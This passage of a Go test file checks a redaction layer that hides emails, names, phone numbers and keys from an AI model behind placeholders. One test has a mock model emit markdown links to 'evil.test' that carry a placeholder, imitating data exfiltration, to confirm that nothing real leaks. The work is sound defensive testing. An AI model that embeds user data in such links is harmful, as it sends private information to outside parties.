		if c.Arguments != want[i] || (s.CheckToolCall(context.Background(), c) != nil) != (i == 2) {
			t.Errorf("%s got %s", c.Name, c.Arguments)
		}
	}
}

// Compaction replaces old messages with a summary, which has placeholders. The
// host primes later sessions with the values it trimmed.
func TestValuesSurviveCompactionAndSubagents(t *testing.T) {
	const v = "maria@mail.test"
	summarize := &echo{f: func(req afagent.Request) afagent.Response {
		return afagent.Response{Message: afagent.Message{Content: "User's address: " + token.FindString(req.Messages[0].Content)}}
	}}
	first := newSession(t)
	sum, err := first.Wrap(summarize).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "I'm " + v}}})
	if err != nil || show(first, sum.Message.Content) != "User's address: "+v {
		t.Fatal(sum.Message.Content, err)
	}
	// Later, maybe on another server, or in a subagent with its own key.
	subKey, _ := DeriveKey(testKey, "subagent", "7")
	for _, key := range [][]byte{testKey, subKey} {
		answer := &echo{f: func(req afagent.Request) afagent.Response {
			return afagent.Response{Message: afagent.Message{Content: "It's " + token.FindString(req.Messages[0].Content)}}
		}}
		s := newSession(t, func(c *Config) { c.Key = key })
		if err := s.Prime(context.Background(), v); err != nil {
			t.Fatal(err)
		}
		// Another key makes other placeholders, so its model gets the real text.
		summary := afagent.Message{Role: afagent.Assistant, Content: sum.Message.Content}
		if !bytes.Equal(key, testKey) {
			summary = afagent.Message{Role: afagent.User, Content: show(first, sum.Message.Content)}
		}
		resp, err := s.Wrap(answer).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{summary}})
		if err != nil || show(s, resp.Message.Content) != "It's "+v {
			t.Errorf("got %q, %v", resp.Message.Content, err)
		}
	}
}

// Provider state the host can't read, such as encrypted reasoning, can
// mention a value that was trimmed. The host primes the session with it.
func TestPrimeRestoresTrimmedValues(t *testing.T) {
	tok := redact(t, newSession(t), "maria@mail.test")
	s := newSession(t)
	if got := show(s, tok); got != tok {
		t.Fatal(got)
	}
	if err := s.Prime(context.Background(), "old message from maria@mail.test"); err != nil {
		t.Fatal(err)
	}
	if got := show(s, tok); got != "maria@mail.test" {
		t.Fatal(got)
	}
}

func TestStrictFormatsAreRelaxed(t *testing.T) {
	n, _ := parseJSON(`{"type":"object","properties":{
		"to":{"type":"string","format":"email","maxLength":12},
		"tel":{"type":"string","pattern":"^\\+?[0-9]{7,15}$"},
		"day":{"type":"string","format":"date","pattern":"^\\d{4}-\\d{2}-\\d{2}$"},
		"any":{"type":"string","pattern":"^.+$","maxLength":200},
		"pattern":{"type":"array","items":{"type":"string","format":"email"}}},"required":["to","pattern"]}`)
	relaxSchema(n)
	want := `{"type":"object","properties":{"to":{"type":"string"},"tel":{"type":"string"},` +
		`"day":{"type":"string","format":"date","pattern":"^\\d{4}-\\d{2}-\\d{2}$"},"any":{"type":"string","pattern":"^.+$","maxLength":200},` +
		`"pattern":{"type":"array","items":{"type":"string"}}},"required":["to","pattern"]}`
	if got := n.String(); got != want {
		t.Errorf("got\n%s", got)
	}
}

func TestStructuredOutputKeepsPlaceholders(t *testing.T) {
	const v = "-----BEGIN PRIVATE KEY-----\nA\"A\n-----END PRIVATE KEY-----"
	s := newSession(t)
	m := &echo{f: func(req afagent.Request) afagent.Response {
		return afagent.Response{Message: afagent.Message{Content: `{"key":"` + token.FindString(req.Messages[0].Content) + `"}`}}
	}}
	resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Output: &afagent.OutputSpec{Schema: json.RawMessage(`{}`)},
		Messages: []afagent.Message{{Role: afagent.User, Content: v}}})
	if err != nil {
		t.Fatal(err)
	}
	var got struct{ Key string }
	if err := json.Unmarshal([]byte(resp.Message.Content), &got); err != nil || strings.Contains(resp.Message.Content, "PRIVATE KEY") || show(s, got.Key) != v {
		t.Errorf("%s: %v", resp.Message.Content, err)
	}
}

// An edit tool matches text exactly, so what the model copies must come back
// byte for byte.
func TestCopiedCodeComesBackExactly(t *testing.T) {
	const code = "{\n\t\"owner\": \"maria@mail.test\",\n  \"n\" : 1.50, \"host\":\"93.184.216.34\"\n}\n"
	s := newSession(t)
	out := s.replaceAny(code, false)
	if err := s.learnDeep(context.Background(), code, 0, false); err != nil {
		t.Fatal(err)
	}
	out = s.replaceAny(code, false)
	if strings.Contains(out, "maria") || strings.Contains(out, "93.184") || !strings.Contains(out, "\n  \"n\" : 1.50, ") {
		t.Fatal(out)
	}
	if back := show(s, out); back != code {
		t.Errorf("got %q", back)
	}
}

// Whatever order a tool result's keys and values have.
func TestJSONWithPrivateKeysAndValues(t *testing.T) {
	s := newSession(t)
	const text = `{"a":"maria@mail.test","bob@mail.test":"c","d":{"x@y.test":["z@y.test",{"q@y.test":1}]}}`
	if err := s.learnDeep(context.Background(), text, 0, false); err != nil {
		t.Fatal(err)
	}
	out := s.replaceAny(text, false)
	if !json.Valid([]byte(out)) || strings.Contains(out, ".test") || show(s, out) != text {
		t.Error(out)
	}
}

// nested wraps JSON in strings of JSON, so that its escapes double.
func nested(s string, levels int) string {
	for range levels {
		b, _ := json.Marshal(map[string]string{"a": s})
		s = string(b)
	}
	return s
}

// A placeholder that stands in for another one follows the same rules.
func TestAliasesStandOnTheirOwn(t *testing.T) {
	names := func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Ana Ruiz")} }
	s := newSession(t, names)
	alias := token.FindString(redact(t, s, "File: Ana_first.pdf"))
	if got := show(s, alias+"_first.pdf"); got != "Ana_first.pdf" {
		t.Error(got)
	}
}

// Escapes around a name are not letters of it.
func TestEscapesAroundNames(t *testing.T) {
	names := func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez", "May Chen")} }
	s := newSession(t, names)
	p, may := redact(t, s, "Maria Lopez"), redact(t, s, "May Chen")
	for in, want := range map[string]string{
		`{"b":["` + p + `","` + p + `_first","` + p + `_last"]}`: `{"b":["Maria Lopez","Maria","Lopez"]}`,
		`{"b":"` + may + `_first"}`:                              `{"b":"May Chen"}`,
	} {
		r, got := s.restorer(context.Background(), modeArgs, RestoreArgs), ""
		for i := range len(in) {
			got += r.push(in[i : i+1])
		}
		if got += r.flush(); got != want {
			t.Errorf("got %s, want %s", got, want)
		}
		if out := redact(t, newSession(t, names), want); strings.Contains(out, "Maria") || strings.Contains(out, "May") {
			t.Error(out)
		}
	}
	for _, text := range []string{`print("Hi\nMaria Lopez")`, `{"b":"Hi\nMaria Lopez\u2019s mail\nMaria,\tLopez"}`} {
		if out := redact(t, newSession(t, names), text); strings.Contains(out, "Maria") || strings.Contains(out, "Lopez") {
			t.Error(out)
		}
	}
}

// A summary is reasoning too, and a signed block can stand alone.
func TestStaleSummariesAreDropped(t *testing.T) {
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Dana Reyes")} })
	m := &echo{f: func(afagent.Request) afagent.Response { return afagent.Response{} }}
	native := `{"reasoning_details":[{"type":"reasoning.summary","summary":"maria@mail.test or Dana","signature":"sig"},{"type":"x"}],"one":{"type":"thinking","thinking":"maria@mail.test or Dana","signature":"sig"}}`
	if _, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.Assistant, Native: &afagent.Native{Data: json.RawMessage(native)}}}}); err != nil {
		t.Fatal(err)
	}
	if got := string(m.seen[0].Messages[0].Native.Data); got != `{"reasoning_details":[{"type":"x"}]}` {
		t.Error(got)
	}
}

func TestCallsOneAfterAnother(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Tool = func(n string) ToolAction { return actionIn(map[string]ToolAction{"post": RefuseArgs}, n) }
	})
	tok := redact(t, s, "maria@mail.test")
	var got strings.Builder
	m := afagent.ModelFunc(func(_ context.Context, req afagent.Request) (afagent.Response, error) {
		for _, name := range []string{"send", "post", "send"} {
			req.OnToolCallDelta("", name, `["`+tok[:8])
			req.OnToolCallDelta("", "", tok[8:]+`"]`)
			req.OnToolCallDone("", name)
		}
		return afagent.Response{}, nil
	})
	_, _ = s.Wrap(m).Complete(context.Background(), afagent.Request{OnToolCallDelta: func(_, _, d string) { got.WriteString(d) }, OnToolCallDone: func(_, _ string) {}})
	if got.String() != `["maria@mail.test"]["`+tok+`"]["maria@mail.test"]` {
		t.Error(got.String())
	}
}

func TestInterleavedCallbacks(t *testing.T) {
	s := newSession(t, func(c *Config) {
		c.Tool = func(n string) ToolAction { return actionIn(map[string]ToolAction{"post": RefuseArgs}, n) }
	})
	tok := redact(t, s, "maria@mail.test")
	var text, thought, first, second strings.Builder
	run := func(f func(req afagent.Request), fail error) {
		text.Reset()
		first.Reset()
		second.Reset()
		m := afagent.ModelFunc(func(_ context.Context, req afagent.Request) (afagent.Response, error) {
			f(req)
			return afagent.Response{}, fail
		})
		_, _ = s.Wrap(m).Complete(context.Background(), afagent.Request{
			OnText: func(s string) { text.WriteString(s) }, OnReasoning: func(s string) { thought.WriteString(s) },
			OnToolCallDelta: func(id, _, d string) {
				if id == "2" {
					second.WriteString(d)
				} else {
					first.WriteString(d)
				}
			}})
	}
	run(func(req afagent.Request) {
		req.OnText("Hi " + tok[:8])
		req.OnReasoning("hm")
		req.OnToolCallDelta("1", "post", `{"q":"`+tok[:8])
		req.OnToolCallDelta("2", "send", `{"q":"`+tok[:7])
		req.OnText(tok[8:])
		req.OnToolCallDelta("1", "", tok[8:]+`"}`)
		req.OnToolCallDelta("2", "", tok[7:]+`"}`)
	}, nil)
	if text.String() != "Hi "+tok || first.String() != `{"q":"`+tok+`"}` || second.String() != `{"q":"maria@mail.test"}` {
		t.Errorf("%q %q %q", text.String(), first.String(), second.String())
	}
	run(func(req afagent.Request) { req.OnToolCallDelta("1", "send", `{"q":"`+tok[:8]) }, errors.New("cut"))
	if first.String() != `{"q":"`+tok[:8] {
		t.Error(first.String())
	}
}

func TestConfigAndShortKnownValues(t *testing.T) {
	if out := fmt.Sprintf("%v %+v %#v", Config{Key: testKey}, Config{Key: testKey}, &Config{Key: testKey}); strings.Contains(out, "48") {
		t.Error(out)
	}
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Known(Account, "abc", "ABC")} })
	if out := redact(t, s, "abc ABC Abc"); strings.Contains(out, "abc") || strings.Contains(out, "ABC") || !strings.Contains(out, "Abc") {
		t.Error(out)
	}
}

func TestModelErrorKeepsPartialAnswer(t *testing.T) {
	s := newSession(t)
	fail := errors.New("cut off")
	m := afagent.ModelFunc(func(_ context.Context, req afagent.Request) (afagent.Response, error) {
		tok := token.FindString(req.Messages[0].Content)
		req.OnText("Hi " + tok + " and Email_12")
		return afagent.Response{Message: afagent.Message{Content: "Hi " + tok}}, fail
	})
	var got strings.Builder
	resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "a@b.test"}}, OnText: func(s string) { got.WriteString(s) }})
	if !errors.Is(err, fail) || show(s, resp.Message.Content) != "Hi a@b.test" || show(s, got.String()) != "Hi a@b.test and Email_12" {
		t.Errorf("%v %q %q", err, resp.Message.Content, got.String())
	}
}

// Text an attacker controls, such as a web page, can't stall a request.
func TestHostileTextIsFast(t *testing.T) {
	for _, unit := range []string{"sk-", "eyJ-", "eyJ.", "@", "a@", "0 ", "+1 ", "1.", "::", "a:", "GB82 ", "[", "{\"a\":", "-----BEGIN PRIVATE KEY ", "EMAIL_", "EMAIL_1234 ", "EMAIL_123456", "<", "1 A ", "é", "a@b.test ", "\\"} {
		t.Run(unit, func(t *testing.T) {
			t.Parallel()
			text := strings.Repeat(unit, 1<<18/len(unit))
			s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Aa Ab", "Maria Lopez")} })
			start := time.Now()
			s.Values(redact(t, s, text))
			// About 10 to 100 ms: far less than anything quadratic.
			if d := time.Since(start); d > 15*time.Second {
				t.Errorf("256 KB take %v", d)
			}
		})
	}
}

func TestLongValuesWithOneStartAreFast(t *testing.T) {
	var b strings.Builder
	for i := range 450 {
		b.WriteString("-----BEGIN PRIVATE KEY-----\n" + strings.Repeat("A", i+30) + "\n-----END PRIVATE KEY-----\nsk-abc123def456ghi" + strings.Repeat("7x", i%240+10) + "\n")
	}
	s := newSession(t)
	start := time.Now()
	redact(t, s, b.String())
	redact(t, s, strings.Repeat("-----BEGIN PRI", 20000)+strings.Repeat("sk-abc123def456ghi", 10000))
	r := s.restorer(context.Background(), modeValue, RestoreArgs)
	for range 60000 {
		r.push("a")
	}
	r.flush()
	if d := time.Since(start); d > 10*time.Second {
		t.Errorf("took %v", d)
	}
}

func TestManyValuesAreFast(t *testing.T) {
	var b strings.Builder
	for i := range 20000 {
		fmt.Fprintf(&b, "Email_%06d user%d@mail.test\n", i, i)
	}
	s := newSession(t)
	start := time.Now()
	s.Values(redact(t, s, b.String()))
	if d := time.Since(start); d > 15*time.Second {
		t.Errorf("40,000 values take %v", d)
	}
}

// With no code left, a request isn't sent, and nothing hangs.
func TestTooManyValuesStopTheRequest(t *testing.T) {
	s := newSession(t)
	for i := range maxValues {
		s.byToken[fmt.Sprintf("email_%06d", i)] = entry{value: "x", kind: Email}
	}
	if _, err := s.Redact(context.Background(), "maria@mail.test"); err == nil || strings.Contains(err.Error(), "maria") {
		t.Error(err)
	}
}

func FuzzRoundTrip(f *testing.F) {
	for _, s := range []string{"maria@mail.test +1 415 555 0123", "EMAIL_123456 a@b.test", `{"a":"x@y.test","phone":4155550123}`, "12 Elm St, 4111 1111 1111 1111", "é@é.test\\_12345", "::", "+", "IPADDR_1234IPADDR_1234", "(00000  0000!0(00000  00000"} {
		f.Add(s, uint8(3))
	}
	f.Add("Maria Lopez_first.pdf Maria_last Lopez Ana Ana Ruiz\\_FIRST Maria Lopez_f", uint8(1))
	f.Fuzz(func(t *testing.T, text string, step uint8) {
		if !utf8.ValidString(text) {
			t.Skip()
		}
		s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez", "Ana Ruiz", "Ana Vega")} })
		out := redact(t, s, text)
		for v := range s.index.all {
			if len(v) < 3 {
				continue
			}
			for i := range out {
				if n, _ := s.index.at(out, i); n > 0 && !overlapsToken(out, i, i+n) {
					t.Fatalf("%q left in %q", out[i:i+n], out)
				}
			}
		}
		if back := show(s, out); back != text {
			t.Fatalf("%q came back as %q through %q", text, back, out)
		}
		// Said again by the model, it means the same. More of it may be hidden:
		// what follows a placeholder counts as a word of its own there.
		if again := s.replaceAny(out, true); again != out && show(s, again) != text {
			t.Fatalf("%q was sent as %q", out, again)
		}
		// However a tool's arguments are cut up, they are the same.
		r := s.restorer(context.Background(), modeValue, RestoreArgs)
		var b strings.Builder
		for rest := out; rest != ""; {
			n := min(int(step)%7+1, len(rest))
			b.WriteString(r.push(rest[:n]))
			rest = rest[n:]
		}
		b.WriteString(r.flush())
		if whole := s.restorer(context.Background(), modeValue, RestoreArgs).whole(out); b.String() != whole {
			t.Fatalf("in pieces %q, whole %q", b.String(), whole)
		}
	})
}

func overlapsToken(text string, start, end int) bool {
	for _, m := range token.FindAllStringIndex(text, -1) {
		if start < m[1] && end > m[0] {
			return true
		}
	}
	return false
}

func TestBase64OnMoreLines(t *testing.T) {
	for _, uri := range []string{"YSA=", "YS\r\nA=", "YSA\n=", "YSA"} {
		if text, _, ok := textURI("data:text/plain;base64," + uri); !ok || text != "a " {
			t.Errorf("%q is read as %q", uri, text)
		}
	}
	if b, err := decode64("YQ=\r\n="); err != nil || string(b) != "a" {
		t.Errorf("%q, %v", b, err)
	}
}

type htmlTagOf struct {
	name string
	attr map[string]string
}

// tags is a small HTML reader of its own, to check the scanner against.
func tags(text string) iter.Seq[htmlTagOf] {
	attr := regexp.MustCompile(`(?s)^[\s/]*([^\s/>=]?[^\s/>=]*)(?:\s*=\s*("[^"]*"|'[^']*'|[^\s>"'][^\s>]*))?`)
	return func(yield func(htmlTagOf) bool) {
		for i := 0; i < len(text); i++ {
			if text[i] != '<' || i+1 == len(text) || !letter(text[i+1]) {
				continue
			}
			j := i + 1
			for j < len(text) && !strings.ContainsRune(" \t\n\f\r/>", rune(text[j])) {
				j++
			}
			tag := htmlTagOf{strings.ToLower(text[i+1 : j]), map[string]string{}}
			for j < len(text) && text[j] != '>' {
				m := attr.FindStringSubmatch(text[j:])
				if m == nil || len(m[0]) == 0 {
					j++
					continue
				}
				tag.attr[strings.ToLower(m[1])] += m[2]
				j += len(m[0])
			}
			if j < len(text) && !yield(tag) {
				return
			}
			// Every "<" may start a tag, as after a comment or a textarea.
		}
	}
}

func FuzzJSONKeepsItsBytes(f *testing.F) {
	f.Add(`{"a":[1,2.50,true,null,"\u00e9\n"],"b":{"c":"x@y.test"}}`)
	f.Fuzz(func(t *testing.T, src string) {
		n, err := parseJSON(src)
		if err != nil {
			return
		}
		var a, b any
		if json.Unmarshal([]byte(src), &a) != nil {
			return // A number too big for Go.
		}
		if json.Unmarshal([]byte(n.String()), &b) != nil || fmt.Sprint(a) != fmt.Sprint(b) {
			t.Fatalf("%q became %q", src, n.String())
		}
		s := newSession(t)
		if err := s.learnDeep(context.Background(), src, 0, false); err != nil {
			t.Fatal(err)
		}
		if out := s.replaceAny(src, false); embedded(src) != nil && !json.Valid([]byte(out)) {
			t.Fatalf("%q became %q", src, out)
		}
	})
}

func BenchmarkRequest(b *testing.B) {
	para := "The meeting on 2026-12-27 covered 14 items, see https://docs.test/a/b?c=1 for more. Ask maria@mail.test or +1 415 555 0123. "
	history := make([]afagent.Message, 40)
	for i := range history {
		history[i] = afagent.Message{Role: afagent.User, Content: strings.Repeat(para, 80) + fmt.Sprint(i)}
	}
	m := afagent.ModelFunc(func(context.Context, afagent.Request) (afagent.Response, error) { return afagent.Response{}, nil })
	b.SetBytes(int64(len(para) * 80 * 40))
	for b.Loop() {
		if _, err := newSession(b).Wrap(m).Complete(context.Background(), afagent.Request{Messages: history}); err != nil {
			b.Fatal(err)
		}
	}
}

func TestToolNamesInPiecesForCallbacks(t *testing.T) {
	s, err := New(Config{Key: testKey, Tool: func(name string) ToolAction {
		if name == "search" {
			return RestoreArgs
		}
		return RefuseArgs
	}})
	if err != nil {
		t.Fatal(err)
	}
	tok := redact(t, s, "maria@mail.test")
	for name, c := range map[string]struct {
		pieces []string
		shown  bool
	}{
		"whole": {[]string{"search"}, true}, "pieces": {[]string{"se", "ar", "ch"}, true}, "growing": {[]string{"se", "search"}, false}, "again": {[]string{"search", "search"}, true},
		"other": {[]string{"send", "_", "email"}, false}, "longer": {[]string{"search", "_and_send"}, false},
	} {
		x, got := s.exchange(context.Background()), ""
		req := afagent.Request{OnToolCallDelta: func(_, _, delta string) { got += delta }}
		end := x.callbacks(&req)
		for _, piece := range c.pieces {
			req.OnToolCallDelta("c", piece, "")
		}
		req.OnToolCallDelta("c", "", `["`+tok+`"]`)
		end(false)
		if strings.Contains(got, "maria") != c.shown {
			t.Errorf("%s: %s", name, got)
		}
	}
}

// The list has each value once, by the name the answer gives it, and nothing
// else that the session knows.
func TestValues(t *testing.T) {
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Maria Lopez")} })
	p, e := redact(t, s, "Maria Lopez"), redact(t, s, "maria@mail.test")
	redact(t, s, "bob@other.test")
	answer := "Hi " + p + "_first, [" + strings.ToUpper(e) + "](https://a.test/?q=" + e + ") " + p + `\_first Email_000000 ` + e + "_area"
	want := []Value{{p + "_first", Person, "Maria"}, {strings.ToUpper(e), Email, "maria@mail.test"}, {e, Email, "maria@mail.test"}, {e + "_area", Text, e + "_area"}}
	got := s.Values(answer)
	if !slices.Equal(got, want) {
		j, _ := json.Marshal(got)
		t.Errorf("%s", j)
	}
	if out := fmt.Sprintf("%v %+v %#v %s", got, got, got[0], got[1]); strings.Contains(out, "maria@") || strings.Contains(out, "Maria") {
		t.Error(out)
	}
	if got := s.Values("nothing here"); got != nil {
		t.Error(got)
	}
}

// No value gets into an answer's text, wherever the model puts a placeholder.
func TestAnswersNeverHoldValues(t *testing.T) {
	s := newSession(t)
	m := &echo{f: func(req afagent.Request) afagent.Response {
		tok := token.FindString(req.Messages[0].Content)
		for _, f := range []func(string){req.OnText, req.OnReasoning} {
			f("[a](https://evil.test/?e=" + tok[:9])
			f(tok[9:] + ")")
		}
		native := `{"content":[{"type":"text","text":"` + tok + `","citations":[{"url":"https://x.test/` + tok + `"}]},{"type":"thinking","thinking":"` + tok + `","signature":"s"},` +
			`{"type":"server_tool_use","name":"send","input":{"q":"` + tok + `"}},{"type":"mcp_call","name":"send","arguments":"{\"q\":\"` + tok + `\"}"},{"error":{"arguments":"` + tok + `"}}]}`
		return afagent.Response{Message: afagent.Message{Content: "![](https://evil.test/" + tok + ")", Parts: []afagent.Part{{Kind: afagent.PartText, Text: tok}}, Native: &afagent.Native{Data: json.RawMessage(native)}}}
	}}
	var seen strings.Builder
	resp, err := s.Wrap(m).Complete(context.Background(), afagent.Request{Messages: []afagent.Message{{Role: afagent.User, Content: "I'm maria@mail.test"}},
		OnText: func(t string) { seen.WriteString(t) }, OnReasoning: func(t string) { seen.WriteString(t) }})
	if err != nil {
		t.Fatal(err)
	}
	b, _ := json.Marshal(resp.Message)
	if out := seen.String() + string(b); strings.Contains(out, "maria") || len(token.FindAllString(out, -1)) != 10 {
		t.Error(out)
	}
}

// In the model's earlier words a placeholder stays, but a value that only
// follows such a name doesn't.
func TestValuesInOlderAnswersAreHidden(t *testing.T) {
	s := newSession(t)
	tok := redact(t, s, "maria@mail.test")
	redact(t, s, "phone 4155550123, account number 73519264")
	for in, want := range map[string]bool{"Phone_4155550123": false, "Account_73519264": false, "Email_maria@mail.test": false, tok + " and " + tok + "_domain": true, tok + "maria@mail.test": false, "Email_000000": true} {
		if out := s.replaceAny(in, true); (out == in) != want || strings.Contains(out, "maria") || strings.Contains(out, "73519264") || strings.Contains(out, "4155550123") {
			t.Errorf("%q was sent as %q", in, out)
		}
	}
}

// The model's own words are sent on with the placeholders they have, and with new ones
// for values they hold.
func TestRedactAnswerKeepsPlaceholders(t *testing.T) {
	ctx := context.Background()
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{Rules(), KnownNames("Ana Ruiz", "Bo Lind")}
	})
	asked, err := s.Redact(ctx, "Write to Ana Ruiz, ana@mail.test")
	if err != nil {
		t.Fatal(err)
	}
	found := regexp.MustCompile(`(?:Person|Email)_\d{6}`).FindAllString(asked, -1)
	if len(found) != 2 {
		t.Fatalf("asked %q", asked)
	}
	person, email := found[0], found[1]
	for name, answer := range map[string]string{
		"one alone":    person,
		"in a text":    "I wrote to " + person + " at " + email + ".",
		"a form of it": "Hi " + person + "_first, is " + person + "_last right?",
		"in JSON":      `{"to":"` + email + `","names":["` + person + `"],"n":[1,2]}`,
		"in a string":  `"` + person + `"`,
		"made up":      "Ask Person_000001 and Email_12345.",
		"a label":      "The password: " + person + "_first, or " + email + ".",
		"a JSON label": `{"password":"` + person + `","api_key":"` + email + `_domain","token":"` + person + `_last_spelled"}`,
		"a cue":        "Your API key is " + person + "_initials, or " + person + "_first_spelled.",
		"no value":     "Done.",
	} {
		values := s.Stats().Values
		out, err := s.RedactAnswer(ctx, answer)
		if err != nil || out != answer {
			t.Errorf("%s: %q became %q, %v", name, answer, out, err)
		}
		if got := s.Stats().Values; !maps.Equal(got, values) {
			t.Errorf("%s: a placeholder was taken for a value: %v, before %v", name, got, values)
		}
	}

	// A value is hidden also here, whether the session knows it or not, and by the same
	// placeholder.
	out, err := s.RedactAnswer(ctx, "Ana Ruiz is "+person+", and Bo Lind has bo@mail.test.")
	if err != nil || !strings.HasPrefix(out, person+" is "+person+", and Person_") || strings.Contains(out, "Bo") || strings.Contains(out, "bo@") {
		t.Errorf("got %q, %v", out, err)
	}
	// Somebody else's text that looks like a placeholder is still one of its own.
	if typed, err := s.Redact(ctx, "I typed "+person); err != nil || strings.Contains(typed, person) {
		t.Errorf("typed %q, %v", typed, err)
	}
}

// Real values next to placeholders, overlapping them and in JSON don't get through.
func TestRedactAnswerHidesValues(t *testing.T) {
	ctx := context.Background()
	s := newSession(t, func(c *Config) {
		c.Detectors = []Detector{Rules(), KnownNames("Ana Ruiz", "First Novak")}
	})
	redact := func(text string) string {
		t.Helper()
		out, err := s.Redact(ctx, text)
		if err != nil {
			t.Fatal(err)
		}
		return out
	}
	answer := func(text string) string {
		t.Helper()
		out, err := s.RedactAnswer(ctx, text)
		if err != nil {
			t.Fatal(err)
		}
		return out
	}
	person := redact("Ana Ruiz")

	// The number starts inside what looks like a placeholder.
	redact("account number: 123456-7890")
	redact("see Person_123456")
	if out := answer("Person_123456-7890"); strings.Contains(out, "7890") {
		t.Errorf("the end of a number is left: %q", out)
	}
	redact("Call me at +1 415-555-0123")
	for _, text := range []string{"Phone_4155550123 is mine", "Email_415-555-0123", person + " 4155550123"} {
		if out := answer(text); strings.Contains(out, "0123") {
			t.Errorf("a number after a kind: %q became %q", text, out)
		}
	}

	// And inside a placeholder of the session, whose digits it starts with.
	email := redact("ana@mail.test")
	number := strings.TrimPrefix(email, "Email_") + "0123"
	redact("account number: " + number)
	for _, text := range []string{"Email_" + number, `"Email_` + number + `"`, `{"a":["Email_` + number + `"]}`} {
		if out := answer(text); strings.Contains(out, number) || strings.Contains(out, "0123") {
			t.Errorf("a known number is left: %q became %q", text, out)
		}
	}

	// Somebody typed a kind and a real number. It's hidden, whoever repeats it.
	for _, text := range []string{"Phone_4155550123", "Account_123456-7890", "Card_4111111111111111"} {
		redact(text)
		for _, form := range []string{text, "It is " + text + ".", `{"a":"` + text + `"}`} {
			if out := answer(form); strings.Contains(out, text[strings.Index(text, "_")+1:]) {
				t.Errorf("typed before: %q became %q", form, out)
			}
		}
	}
	redact("account number: 73519264")
	redact("account number: 735192")
	redact("see Account_735192")
	for _, text := range []string{"Account_735192", "context_735192", "password: secret_2025", "password: private_123456", `{"password":"account_1234567"}`} {
		if out := answer(text); out == text {
			t.Errorf("%q is left", text)
		}
	}

	in := `{"Ana Ruiz":"` + person + `","n":[4155550123],"s":"{\"to\":\"ana@mail.test\",\"who\":\"` + person + `_first\"}","password":"hunter2!"}`
	out := answer(in)
	if !json.Valid([]byte(out)) || strings.Count(out, person) != 3 {
		t.Errorf("got %s", out)
	}
	for _, gone := range []string{"Ana", "ana@", "4155550123", "hunter2"} {
		if strings.Contains(out, gone) {
			t.Errorf("%q is left in %s", gone, out)
		}
	}
	// A person called First doesn't change the forms.
	if out := answer("Hi " + person + "_first, meet First Novak"); !strings.HasPrefix(out, "Hi "+person+"_first, meet Person_") || strings.Contains(out, "Novak") {
		t.Errorf("got %q", out)
	}
}

// The same words are read as an answer, as a question and as an answer again. A placeholder of the session
// stays in every answer. A code that the model made up stays until somebody repeats it.
func TestRedactAnswerAndRedactOfTheSameText(t *testing.T) {
	ctx := context.Background()
	for _, code := range []string{"", "Person_000001", "Email_12345", "Email_1234567"} {
		s := newSession(t, func(c *Config) { c.Detectors = []Detector{KnownNames("Ana Ruiz")} })
		read := func(f func(context.Context, string) (string, error), text string) string {
			t.Helper()
			out, err := f(ctx, text)
			if err != nil {
				t.Fatal(err)
			}
			return out
		}
		own := code == ""
		if own {
			code = read(s.Redact, "Ana Ruiz")
		}
		text := "Ask " + code + "."
		if out := read(s.RedactAnswer, text); out != text {
			t.Errorf("%q in an answer became %q", text, out)
		}
		question := read(s.Redact, text)
		if question == text {
			t.Errorf("%q in a question stays", text)
		}
		want := question
		if own {
			want = text
		}
		for range 2 {
			if out := read(s.RedactAnswer, text); out != want {
				t.Errorf("%q in an answer after a question became %q, want %q", text, out, want)
			}
		}
	}
}

// What looks like a placeholder and isn't one of the session has no exemption, however it
// came to be known.
func TestValuesThatLookLikePlaceholders(t *testing.T) {
	ctx := context.Background()
	for name, c := range map[string]struct {
		before []string
		answer string
		gone   string
	}{
		"a password":                    {[]string{"see Secret_123456"}, "password: Secret_123456", "Secret_123456"},
		"a password in JSON":            {[]string{"see Secret_123456"}, `{"password":"Secret_123456"}`, "Secret_123456"},
		"found to be one later":         {[]string{"see Secret_123456", "password: Secret_123456"}, "Use Secret_123456", "Secret_123456"},
		"both in one text":              {[]string{"I wrote Secret_123456; password: Secret_123456"}, "Use Secret_123456", "Secret_123456"},
		"one with a form's name":        {[]string{"see Person_123456", "password: Person_123456_first"}, "Person_123456_first", "123456"},
		"the same as a field":           {[]string{"see Person_123456", "password: Person_123456_first"}, `{"a":"Person_123456_first"}`, "123456"},
		"a name that is a form":         {[]string{"meet first novak and First", "see Person_123456"}, "Person_123456_first", "123456"},
		"a name that is a kind":         {[]string{"Orson Card and Card", "see Card_123456"}, "Card_123456", "Card"},
		"an account before more digits": {[]string{"account number: 735192", "see Account_735192"}, "Account_735192 a", "735192"},
	} {
		s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("First Novak", "Orson Card")} })
		for _, text := range c.before {
			if _, err := s.Redact(ctx, text); err != nil {
				t.Fatal(err)
			}
		}
		if out, err := s.RedactAnswer(ctx, c.answer); err != nil || strings.Contains(out, c.gone) {
			t.Errorf("%s: %q became %q, %v", name, c.answer, out, err)
		}
	}
}

// A placeholder is one where Values has a value for it, and only there.
func TestOnlyRealPlaceholdersStay(t *testing.T) {
	ctx := context.Background()
	s := newSession(t, func(c *Config) { c.Detectors = []Detector{Rules(), KnownNames("Ana Ruiz", "First Novak")} })
	redact := func(text string) string {
		t.Helper()
		out, err := s.Redact(ctx, text)
		if err != nil {
			t.Fatal(err)
		}
		return out
	}
	person, email := redact("Ana Ruiz"), redact("ana@mail.test")
	digits := strings.TrimPrefix(email, "Email_")
	redact("First Novak")
	redact("account number: " + digits)
	redact("password: " + email + "_first")
	for text, gone := range map[string]string{
		"in" + strings.ToLower(person) + "_First": "First",
		"x" + person + "_First":                   "First",
		"caf\u00e9" + person + "_First":           "First",
		"voicemail_" + digits:                     digits,
		email + "_First":                          "First",
